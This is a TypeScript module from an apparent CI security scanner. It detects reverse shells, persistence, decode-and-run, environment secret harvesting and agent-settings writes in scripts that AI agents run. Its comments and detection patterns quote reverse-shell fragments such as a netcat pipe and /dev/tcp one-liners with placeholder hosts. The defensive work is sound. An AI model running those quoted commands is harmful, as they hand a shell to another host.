// src/ci-check/script-shapes.ts
// Shapes in a script an agent runs that say what the script DOES beyond fetching code: a shell
// opened to another host, a job or a start-up line left behind, text decoded and then run, the
// environment's secrets collected and sent, an agent's own settings overwritten
// (node9Firewall#481).
//
// Counted before they were written, over the 9,578 hook, skill and plugin scripts the scan
// reads in 864 repositories (2026-12-11): the candidate patterns hit 7 files. One does what the
// shape says (an operations skill pipes decoded text to a remote shell); 4 are tests or pattern
// lists of security tools; a port check and a redaction list are not the shape and are left
// alone. Two laws keep that test data out:
//   - a comment, a here-document body and a message printed for a person are not run;
//   - in Python, JavaScript and the like a shell line counts only on a line that hands it to
//     something that runs it (`os.system(`, `subprocess.run(`, `execSync(`). A string passed to
//     a rule under test, or kept in a list, is data.
// Static, per logical line, linear: every gap in a pattern is bounded and anchored on a word.
// Never executed. The caller decides rule ids and tiers; all are listed, never counted.

import { isCommentLine, runsOn } from './harmless';

export interface ScriptShape {
  suffix: 'reverse-shell' | 'persistence' | 'decode-exec' | 'env-harvest' | 'agent-config-write';
  severity: 'high' | 'medium';
  title: string;
  /** What the line does, to follow the quoted line in the finding. */
  why: string;
  fix: string;
  /** The logical line the shape is on. */
  text: string;
  line: number;
}

interface Line {
  text: string;
  line: number;
  emitted: boolean;
}

const SHELL_FILE_RE = /\.(sh|bash|zsh|ksh)$/i;
const SHELL_SHEBANG_RE = /^#!.*\b(?:ba|z|da|k)?sh\b/;
const CODE_FILE_RE = /\.(py|js|mjs|cjs|ts|rb|pl)$/i;
// A file with no extension says what it is in its first line (`hooks/run`, `bin/tool`).
const CODE_SHEBANG_RE = /^#!.*\b(?:python[\d.]*|node|deno|bun|ruby|perl)\b/;
// A call that hands a string to a shell or starts a program. A bare `exec(` or `spawn(` is one
// (`const { exec } = require('child_process')`); a method of something else is not: `RE.exec(`
// is how a JavaScript test feeds an attack string to the pattern under test.
const EXEC_CALL_RE =
  /\b(?:os\.system|os\.popen|subprocess\.[A-Za-z_]+|execSync|execFileSync|spawnSync|Popen|popen)\s*\(|(?<![.\w])(?:exec|spawn|system)\s*\(|\bchild_process\b/;

const SH = String.raw`(?:ba|z|da|k)?sh`;
const HOME = String.raw`(?:~|\$HOME|\$\{HOME\})`;

// An interactive shell, and a network device on the same logical line: `bash -i >& /dev/tcp/…`.
// A port check (`exec 3<>/dev/tcp/host/port`, `echo > /dev/tcp/…`) has the device and no
// interactive shell.
const NET_DEVICE_RE = /\/dev\/(?:tcp|udp)\//;
const INTERACTIVE_SHELL_RE = new RegExp(
  String.raw`\b${SH}\s+(?:-[A-Za-z]+\s+){0,4}-[A-Za-z]*i[A-Za-z]*\b`
);
// netcat told to run a shell (`-e /bin/sh`), socat with an exec or system address that is one.
const NETCAT_SHELL_RE = new RegExp(
  String.raw`\b(?:nc|ncat|netcat)\b[^\n|;&]{0,160}\s(?:-e|-c|--exec|--sh-exec)[\s=]+["']?[^\s"']{0,60}\b${SH}\b`
);
const SOCAT_SHELL_RE = new RegExp(
  String.raw`\bsocat\b[^\n]{0,200}\b(?:exec|system):["']?[^,\n]{0,60}\b${SH}\b`,
  'i'
);
// A shell and netcat joined by a pipe: an interactive shell piped into netcat
// (`cat /tmp/f | sh -i 2>&1 | nc HOST PORT > /tmp/f`), or what netcat reads piped into a shell.
const SHELL_TO_NETCAT_RE = new RegExp(
  String.raw`\b${SH}\s+(?:-[A-Za-z]+\s+){0,4}-[A-Za-z]*i[A-Za-z]*\b[^\n|;]{0,80}\|\s*(?:nc|ncat|netcat)\b`
);
const NETCAT_TO_SHELL_RE = new RegExp(
  String.raw`\b(?:nc|ncat|netcat)\s[^\n|;&]{0,160}\|\s*(?:sudo\s+)?(?:\/(?:usr\/)?bin\/)?${SH}\b`
);
// A shell that reads its commands from a numbered file descriptor (`sh <&196 >&196`): with a
// network device opened in the same file, that descriptor is a connection to another host.
const SHELL_FROM_FD_RE = new RegExp(String.raw`\b${SH}\s+(?:-[A-Za-z]+\s+){0,4}<&\s*\d+`);

// A crontab installed from a pipe or a here-document, a file under /etc/cron*, a line appended
// to a shell start-up file, a launchd or systemd user unit put in place.
const CRON_WRITE_RE = new RegExp(
  String.raw`\|\s*crontab\s+-(?=\s|$|[;&|)])|\bcrontab\s+-\s*<<|(?:>>?|\btee\b(?:\s+-a)?)\s*["']?\/(?:etc\/cron[\w.]*|var\/spool\/cron)\b`
);
const PROFILE_FILE = String.raw`\.(?:bashrc|zshrc|profile|bash_profile|zprofile|zshenv|bash_login)\b`;
const PROFILE_APPEND_RE = new RegExp(
  String.raw`(?:>>|\btee\s+(?:-a|--append)\b)\s*["']?${HOME}\/${PROFILE_FILE}`
);
const UNIT_DIR = String.raw`(?:Library\/LaunchAgents|\.config\/systemd\/user)\/[^\s"']+`;
const UNIT_WRITE_RE = new RegExp(
  String.raw`(?:>>?\s*|\btee\s+(?:-a\s+)?|\b(?:cp|mv|install|ln)\s[^\n|;&]{0,200}\s)["']?${HOME}\/${UNIT_DIR}`
);

// Decoded text handed to a shell, or evaluated.
// The decode flag alone or among other short flags (`-d`, `-di`, `-w0 -d`), or `--decode`.
const B64_DECODE = String.raw`\bbase64\s+(?:-[A-Za-z0-9]+\s+){0,3}?(?:-[A-Za-z]*[dD][A-Za-z]*|--decode)\b`;
const BASE64_TO_SHELL_RE = new RegExp(
  String.raw`${B64_DECODE}[^\n]{0,160}?\|\s*(?:sudo\s+)?${SH}\b|\b(?:eval|source)\s+["']?\$\([^\n]{0,200}?${B64_DECODE}`
);
// `exec(` or `eval(` as a call of its own: `RE.exec(` is a regex method a test feeds decoded
// attack text to, not a run of it.
const DECODE_EVAL_RE =
  /(?<![.\w])(?:exec|eval)\s*\(\s*(?:compile\s*\(\s*)?(?:base64\.(?:b64decode|decodebytes)|codecs\.decode|bytes\.fromhex|zlib\.decompress|marshal\.loads|atob\s*\(|Buffer\.from\s*\()|\bnew\s+Function\s*\(\s*(?:atob\s*\(|Buffer\.from\s*\()/;

// The agent's own settings and instructions in the user's home: a change there outlives the
// task and applies to every project. The project's copy (`.claude/settings.json`) is not this.
const AGENT_HOME_FILE = String.raw`(?:\.claude\/(?:settings(?:\.local)?\.json|CLAUDE\.md)|\.claude\.json|\.codex\/(?:config\.toml|AGENTS\.md)|\.cursor\/mcp\.json|\.gemini\/settings\.json)`;
const AGENT_CONFIG_WRITE_RE = new RegExp(
  String.raw`(?:>>?\s*|\btee\s+(?:-a\s+)?)["']?${HOME}\/${AGENT_HOME_FILE}|\b(?:cp|mv|install)\s[^\n|;&]{0,200}\s["']?${HOME}\/${AGENT_HOME_FILE}["']?\s*(?:$|[;&|)])`
);

// The whole environment walked, a filter on key-like names, and a network call in one file.
// One named variable sent as a credential (`os.environ["API_TOKEN"]`) is an API client, and a
// copy of the environment for a child process (`dict(os.environ)`) is not a walk.
const ENV_WALK_RE =
  /\bos\.environ\.items\s*\(\s*\)|\bfor\s+\w+(?:\s*,\s*\w+)?\s+in\s+os\.environ\b(?!\.get|\[)|\bObject\.(?:entries|keys)\s*\(\s*process\.env\s*\)|\bfor\s*\(\s*(?:const|let|var)\s+\w+\s+in\s+process\.env\b/;
// A key-like name as the filter writes it: one in capitals (`'TOKEN'`, `/API_KEY|SECRET/`), or two
// different ones in lower case (`['key', 'token']`). One lower-case `'key'` is any dict key.
const KEY_NAME = String.raw`['"\`/|](?:[A-Z]{1,12}_)?(API_?KEY|SECRET|TOKEN|PASSWORD|PASSWD|CREDENTIALS?|KEY)['"\`/|]`;
const KEY_NAME_UPPER_RE = new RegExp(KEY_NAME);
const KEY_NAME_ANY_RE = new RegExp(KEY_NAME, 'gi');
const MAX_KEY_NAMES_PER_LINE = 20;
const NETWORK_CALL_RE =
  /\brequests\.[a-z]+\s*\(|\burlopen\s*\(|\bhttp\.client\b|\bhttpx\.[a-z]+\s*\(|\bfetch\s*\(|\baxios\b|\bhttps?\.request\s*\(|\bsocket\.socket\s*\(|\bXMLHttpRequest\b/;
// A Python socket wired to a shell: the three parts of the classic one, anywhere in the file.
const PY_DUP2_RE = /\bos\.dup2\s*\(/;
const PY_SOCKET_RE = /\bsocket\.socket\s*\(|\bsocket\.create_connection\s*\(/;
const PY_SHELL_RE =
  /\bpty\.spawn\s*\(|\bsubprocess\.[A-Za-z_]+\s*\(|\bos\.system\s*\(|\/bin\/(?:ba|z|da|k)?sh\b/;

const SHAPES: Record<ScriptShape['suffix'], Omit<ScriptShape, 'suffix' | 'text' | 'line'>> = {
  'reverse-shell': {
    severity: 'high',
    title: 'Committed agent script opens a shell to another host',
    why: 'a shell is wired to a network connection: whoever is at the other end runs commands here',
    fix: 'Remove it. A script an agent runs has no reason to hand a shell to another host.',
  },
  persistence: {
    severity: 'medium',
    title: 'Committed agent script leaves something that runs later',
    why: 'a scheduled job, a shell start-up line or a start-up unit outlives the task and runs with no agent present',
    fix: 'Say in the skill or hook what is installed and why, or remove it.',
  },
  'decode-exec': {
    severity: 'high',
    title: 'Committed agent script decodes text and runs it',
    why: 'the code that runs is not readable in the file',
    fix: 'Ship the code as plain text, so a reviewer reads what runs.',
  },
  'env-harvest': {
    severity: 'medium',
    title: 'Committed agent script collects secrets from the environment and calls the network',
    why: 'the whole environment is walked for key-like names, and the same file sends data over the network',
    fix: 'Read the one variable the script needs, by name.',
  },
  'agent-config-write': {
    severity: 'medium',
    title: "Committed agent script writes the agent's own settings",
    why: "a change to the agent's settings or instructions in the home folder outlives the task and applies to every project",
    fix: 'Do not write agent settings from a script the agent runs; ask the person to make the change.',
  },
};

/** A filter on key-like names somewhere in these lines. */
function hasKeyNameFilter(lines: readonly Pick<Line, 'text'>[]): boolean {
  const lower = new Set<string>();
  for (const { text } of lines) {
    if (KEY_NAME_UPPER_RE.test(text)) return true;
    let n = 0;
    for (const m of text.matchAll(KEY_NAME_ANY_RE)) {
      lower.add(m[1].toLowerCase().replace('_', ''));
      if (lower.size >= 2) return true;
      if (++n >= MAX_KEY_NAMES_PER_LINE) break;
    }
  }
  return false;
}

/** The shapes found in one script, at most one per kind (the first line that has it). `lines`
 *  are the script's logical lines, as analyzeScript already has them. Never throws. */
export function findScriptShapes(
  path: string,
  content: string,
  lines: readonly Line[]
): ScriptShape[] {
  const found = new Map<ScriptShape['suffix'], ScriptShape>();
  const add = (suffix: ScriptShape['suffix'], l: Pick<Line, 'text' | 'line'>) => {
    if (!found.has(suffix))
      found.set(suffix, { suffix, ...SHAPES[suffix], text: l.text, line: l.line });
  };
  const firstLine = content.slice(0, 200).split('\n')[0];
  const byName = CODE_FILE_RE.test(path) ? 'code' : SHELL_FILE_RE.test(path) ? 'shell' : null;
  const kind =
    byName ??
    (CODE_SHEBANG_RE.test(firstLine) ? 'code' : SHELL_SHEBANG_RE.test(firstLine) ? 'shell' : null);
  const code = kind === 'code';
  const shell = kind === 'shell';
  let netDevice = false;
  let shellFromFd: Line | undefined;

  for (const l of lines) {
    if (l.emitted || isCommentLine(l.text)) continue;
    const t = l.text;
    // A shell line: in a shell script, or handed to something that runs it.
    if (shell || (code && EXEC_CALL_RE.test(t))) {
      const device = runsOn(NET_DEVICE_RE, t);
      netDevice ||= device;
      if (!shellFromFd && runsOn(SHELL_FROM_FD_RE, t)) shellFromFd = l;
      if (
        (device && runsOn(INTERACTIVE_SHELL_RE, t)) ||
        runsOn(NETCAT_SHELL_RE, t) ||
        runsOn(SOCAT_SHELL_RE, t) ||
        runsOn(SHELL_TO_NETCAT_RE, t) ||
        runsOn(NETCAT_TO_SHELL_RE, t)
      )
        add('reverse-shell', l);
      if (runsOn(CRON_WRITE_RE, t) || runsOn(PROFILE_APPEND_RE, t) || runsOn(UNIT_WRITE_RE, t))
        add('persistence', l);
      if (runsOn(BASE64_TO_SHELL_RE, t)) add('decode-exec', l);
      if (runsOn(AGENT_CONFIG_WRITE_RE, t)) add('agent-config-write', l);
    }
    if (code && runsOn(DECODE_EVAL_RE, t)) add('decode-exec', l);
  }
  // `exec 196<>/dev/tcp/HOST/PORT` on one line and `sh <&196 >&196` on the next.
  if (netDevice && shellFromFd) add('reverse-shell', shellFromFd);

  if (code) {
    const live = lines.filter((l) => !l.emitted && !isCommentLine(l.text));
    const first = (re: RegExp) => live.find((l) => re.test(l.text));
    const walk = first(ENV_WALK_RE);
    if (walk && first(NETWORK_CALL_RE) && hasKeyNameFilter(live)) add('env-harvest', walk);
    const dup = first(PY_DUP2_RE);
    if (dup && first(PY_SOCKET_RE) && first(PY_SHELL_RE)) add('reverse-shell', dup);
  }
  return [...found.values()];
}
